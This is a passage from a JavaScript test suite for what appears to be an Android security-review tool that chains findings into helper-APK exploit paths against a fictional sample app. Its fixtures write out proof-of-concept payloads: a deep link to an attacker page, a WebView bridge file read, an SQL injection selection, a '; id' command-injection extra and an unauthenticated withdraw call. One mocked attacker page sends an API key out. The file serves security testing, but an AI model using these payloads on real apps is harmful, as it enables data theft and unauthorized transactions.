        }],
      },
    },
    context: chainContext,
    document: { findings: [] },
  });
  assert.ok(graph.nodes.some((node) => node.id === "credential:vault-1"));
  assert.ok(graph.nodes.some((node) => node.id === "account:acct-9"));
  assert.ok(graph.nodes.some((node) => node.id === "endpoint:https://api.acme.test/v1/notes/2"));
  assert.equal(JSON.stringify(graph).includes("super-secret-preview"), false);
});


function helperReviewFixture() {
  const context = {
    apk: {
      package: "com.sample.mobile",
      target_sdk: 34,
      components: {
        activities: [{
          name: "com.sample.mobile.DeepLinkActivity",
          exported: true,
          intent_filters: [{
            actions: ["android.intent.action.VIEW"],
            categories: ["android.intent.category.DEFAULT", "android.intent.category.BROWSABLE"],
            data: [{ scheme: "sample", host: "open", pathPrefix: "/" }],
          }],
        }, {
          name: "com.sample.mobile.DiagnosticsActivity",
          exported: true,
          intent_filters: [],
        }],
        services: [{ name: "com.sample.mobile.SampleKeyService", exported: true }],
        providers: [{ name: "com.sample.mobile.LabProvider", exported: true, authorities: ["com.sample.mobile.provider"] }],
        receivers: [],
      },
    },
  };
  const findings = [
    {
      id: "FN-02",
      severity: "critical",
      status: "confirmed",
      title: "Exported deep link loads attacker-controlled URLs into a WebView with a token bridge",
      impact: "Any app can launch DeepLinkActivity with a hosted URL and read app-private files through DocumentBridge.",
      proof_of_concept: {
        type: "adb",
        code: "adb shell am start -a android.intent.action.VIEW -n com.sample.mobile/.DeepLinkActivity -d 'sample://open?url=<ATTACKER_PAGE_URL>'",
        steps: ["Host a page at <ATTACKER_PAGE_URL> that calls DocumentBridge.readFile('/data/data/com.sample.mobile/shared_prefs/lab_prefs.xml')."],
      },
      android_scan_validation: {
        status: "confirmed",
        helper_spec: {
          package_name: "com.helioscan.probe.pdeep",
          operation: "start_activity",
          target_package: "com.sample.mobile",
          action: "android.intent.action.VIEW",
          data: "sample://open?url=<ATTACKER_PAGE_URL>",
          extras: {},
          target_sdk: 34,
        },
      },
    },
    {
      id: "FN-21",
      severity: "critical",
      status: "confirmed",
      title: "DocumentBridge.readFile exposes arbitrary local file reads to page JavaScript",
      impact: "A page in the preview WebView can read app-private shared preferences.",
      proof_of_concept: {
        type: "adb",
        code: "<script>DocumentBridge.readFile('/data/data/com.sample.mobile/shared_prefs/lab_prefs.xml')</script>",
        steps: ["Host a page at <ATTACKER_PAGE_URL> and launch DeepLinkActivity."],
      },
      dynamic_validation: {
        status: "confirmed",
        helper_spec: {
          package_name: "com.helioscan.probe.pdeep2",
          operation: "start_activity",
          target_package: "com.sample.mobile",
          target_component: "com.sample.mobile/com.sample.mobile.DeepLinkActivity",
          action: "android.intent.action.VIEW",
          data: "sample://open?url=http://10.0.2.2:8080/attacker-page/oldtoken/data",
          extras: {},
          target_sdk: 34,
        },
      },
    },
    {
      id: "FN-18",
      severity: "critical",
      status: "confirmed",
      title: "Exported LabProvider concatenates caller-controlled selection into raw SQL",
      impact: "Any app can query content://com.sample.mobile.provider/accounts with a crafted selection.",
      proof_of_concept: {
        type: "adb",
        code: "adb shell content query --uri content://com.sample.mobile.provider/accounts --where \"\\'OR\\'1=\\'1\"",
        request: { commands: [{ argv: ["shell", "content", "query", "--uri", "content://com.sample.mobile.provider/accounts", "--where", "\\'OR\\'1=\\'1"] }] },
        steps: [],
      },
    },
    {
      id: "FN-48",
      severity: "critical",
      status: "confirmed",
      title: "Exported LabProvider withdrawal call lacks caller authentication and account ownership checks",
      impact: "Any app can invoke call(\"withdraw\") with an arbitrary accountId and amount.",
      proof_of_concept: {
        type: "manual",
        code: "Bundle extras = new Bundle(); extras.putLong(\"accountId\", 1L); extras.putInt(\"amount\", 1); getContentResolver().call(Uri.parse(\"content://com.sample.mobile.provider\"), \"withdraw\", null, extras);",
        steps: [],
      },
    },
    {
      id: "FN-22",
      severity: "high",
      status: "confirmed",
      title: "Exported SampleKeyService lets any app read device key preferences",
      impact: "Any app can bind to SampleKeyService and invoke getDeviceKey(\"vault\").",
      proof_of_concept: {
        type: "manual",
        code: "ISampleKeyService api = ISampleKeyService.Stub.asInterface(binder); api.getDeviceKey(\"vault\");",
        steps: ["Bind and call getDeviceKey(\"vault\")."],
      },
    },
    {
      id: "FN-01",
      severity: "critical",
      status: "confirmed",
      title: "Command injection through exported activity extra host",
      impact: "A helper app can launch DiagnosticsActivity with a crafted host extra and execute a shell command.",
      proof_of_concept: {
        type: "adb",
        code: "adb shell 'am start -n com.sample.mobile/.DiagnosticsActivity --es host \"; id\"'\nadb shell input tap 270 468",
        steps: ["Launch DiagnosticsActivity with the crafted host extra.", "Tap the Run test button."],
      },
      dynamic_validation: {
        status: "confirmed",
        helper_spec: {
          package_name: "com.helioscan.probe.pdiag",
          operation: "start_activity",
          target_package: "com.sample.mobile",
          target_component: "com.sample.mobile/com.sample.mobile.DiagnosticsActivity",
          extras: { host: "; id" },
          observe_tap: true,
          target_sdk: 34,
        },
      },
    },
  ];
  const document = { findings };
  const review = { partial: { apk: context.apk } };
  const graph = buildAttackFactGraph({ review, context, document });
  return { context, document, review, graph };
}

test("deterministic paths prefer helper-APK exploit chains and build a provider mission", () => {
  const { context, document, review, graph } = helperReviewFixture();
  const paths = deterministicPaths(graph, { review, context, document });
  const helperPaths = paths.filter((item) => item.origin === "helper");
  assert.ok(helperPaths.length >= 4);
  for (const item of helperPaths) {
    assert.equal(pathIsFullyExecutable(item, { review, context, graph, document }), true, item.title);
    assert.equal(item.steps[0].kind, "helper");
    assert.equal(item.steps[0].safety, "state_changing");
  }
  const mission = helperPaths.find((item) => item.required_facts.includes("finding:FN-18") && item.required_facts.includes("finding:FN-48"));
  assert.ok(mission);
  const step = mission.steps[0];
  assert.equal(step.helper_operation, "mission");
  assert.equal(step.helper_steps.length, 2);
  assert.equal(step.helper_steps[0].operation, "query_provider");
  assert.equal(step.helper_steps[1].operation, "call_provider");
  assert.equal(step.helper_steps[1].extras.accountId, "{{step1.values.accountId}}");

  const webview = helperPaths.find((item) => item.required_facts.includes("finding:FN-02"));
  assert.ok(webview);
  assert.equal(webview.steps[0].helper_attacker_page, true);
  assert.ok(webview.steps[0].helper_attacker_files.includes("/data/data/com.sample.mobile/shared_prefs/lab_prefs.xml"));
  // Duplicate findings on the same deep link collapse into one helper path.
  assert.equal(helperPaths.filter((item) => /deep-link WebView/i.test(item.title)).length, 1);
  const diagnostics = helperPaths.find((item) => item.required_facts.includes("finding:FN-01"));
  assert.ok(diagnostics);
  assert.equal(diagnostics.steps[0].helper_steps[0].operation, "start_activity");
  assert.equal(diagnostics.steps[0].helper_steps[0].observe_tap, true);
  // The old adb-only deep link replay template is suppressed by the helper path.
  assert.equal(paths.some((item) => item.origin === "deterministic" && /deep link handling/i.test(item.title)), false);
});

test("executing a provider helper mission records real step evidence", async () => {
  const { context, document, review, graph } = helperReviewFixture();
  const paths = deterministicPaths(graph, { review, context, document });
  const path = paths.find((item) => item.steps[0]?.helper_steps?.length === 2);
  assert.ok(path);
  let builtSpec = null;
  let runOptions = null;
  const helperDeps = {
    buildHelperApk: async (spec) => {
      builtSpec = spec;
      return { ok: true, helper: { helper_id: "helper-mission", package_name: spec.package_name, label: spec.label } };
    },
    runHelperProbe: async (helper, options) => {
      runOptions = options;
      return {
        status: "confirmed",
        reason: "The helper APK (different package) completed a 2-step mission under one attacker UID.",
        evidence: {
          helper,
          commands: [],
          observations: [{
            operation: "mission",
            succeeded: true,
            steps: [
              { index: 1, operation: "query_provider", result: { rows: 3, values: { _id: "1", owner: "alice" }, excerpt: "_id=1 | owner=alice | balance=5000" } },
              { index: 2, operation: "call_provider", result: { called: true, ok: true, method: "withdraw", result: { owner: "alice", balance: 4999 }, excerpt: "owner=alice | balance=4999" } },
            ],
          }],
          exfil: { body: { probe: { operation: "mission", succeeded: true } } },
        },
      };
    },
    androidAttackerHost: async () => null,
    androidAttackerResult: async () => ({ received: false }),
  };
  const result = await executeAttackPath({
    review,
    path,
    graph,
    document,
    context,
    allowStateChanging: true,
    helperDeps,
  });
  assert.equal(result.status, "succeeded");
  assert.equal(builtSpec.operation, "mission");
  assert.equal(builtSpec.steps.length, 2);
  assert.equal(runOptions.allowStateChanging, true);
  assert.equal(runOptions.installTarget, false);
  assert.equal(result.steps[0].status, "succeeded");
  assert.match(result.steps[0].output, /step 1 query_provider rows=3/);
  assert.match(result.steps[0].output, /step 2 call_provider withdraw ok=true/);
  assert.equal(result.steps[0].helper.helper_id, "helper-mission");
});

test("executing an attacker-page helper path replaces the placeholder with a fresh hosted URL", async () => {
  const { context, document, review, graph } = helperReviewFixture();
  const paths = deterministicPaths(graph, { review, context, document });
  const path = paths.find((item) => item.steps[0]?.helper_attacker_page);
  assert.ok(path);
  let builtSpec = null;
  let hostPayload = null;
  const helperDeps = {
    buildHelperApk: async (spec) => {
      builtSpec = spec;
      return { ok: true, helper: { helper_id: "helper-page", package_name: spec.package_name } };
    },
    runHelperProbe: async (helper, options) => ({
      status: "confirmed",
      reason: "The helper APK launched the exported activity.",
      evidence: {
        helper,
        commands: [],
        observations: [{ operation: "start_activity", started: true, resolved_component: "com.sample.mobile/.DeepLinkActivity" }],
      },
      attackerPageToken: options.attackerPageToken,
    }),
    androidAttackerHost: async (_reviewId, payload) => {
      hostPayload = payload;
      return { url: "http://10.0.2.2:8080/attacker-page/fresh-token/data", token: "fresh-token" };
    },
    androidAttackerResult: async () => ({
      received: true,
      body: {
        bridge_present: true,
        methods: ["getToken", "readFile"],
        files: [{ path: "/data/data/com.sample.mobile/shared_prefs/lab_prefs.xml", content: "<map><string name=\"api_key\">secret-value</string></map>" }],
      },
    }),
  };
  const result = await executeAttackPath({
    review,
    path,
    graph,
    document,
    context,
    allowStateChanging: true,
    helperDeps,
  });
  assert.equal(result.status, "succeeded");
  assert.ok(hostPayload.files.includes("/data/data/com.sample.mobile/shared_prefs/lab_prefs.xml"));
  assert.match(builtSpec.data, /attacker-page\/fresh-token\/data/);
  assert.doesNotMatch(builtSpec.data, /ATTACKER_PAGE_URL|oldtoken/);
  assert.equal(builtSpec.seed_target, true);
  assert.match(result.steps[0].output, /lab_prefs\.xml/);
  assert.match(result.steps[0].output, /api_key/);
  assert.match(result.steps[0].reason, /exfiltrated 1 app-private file/i);
});
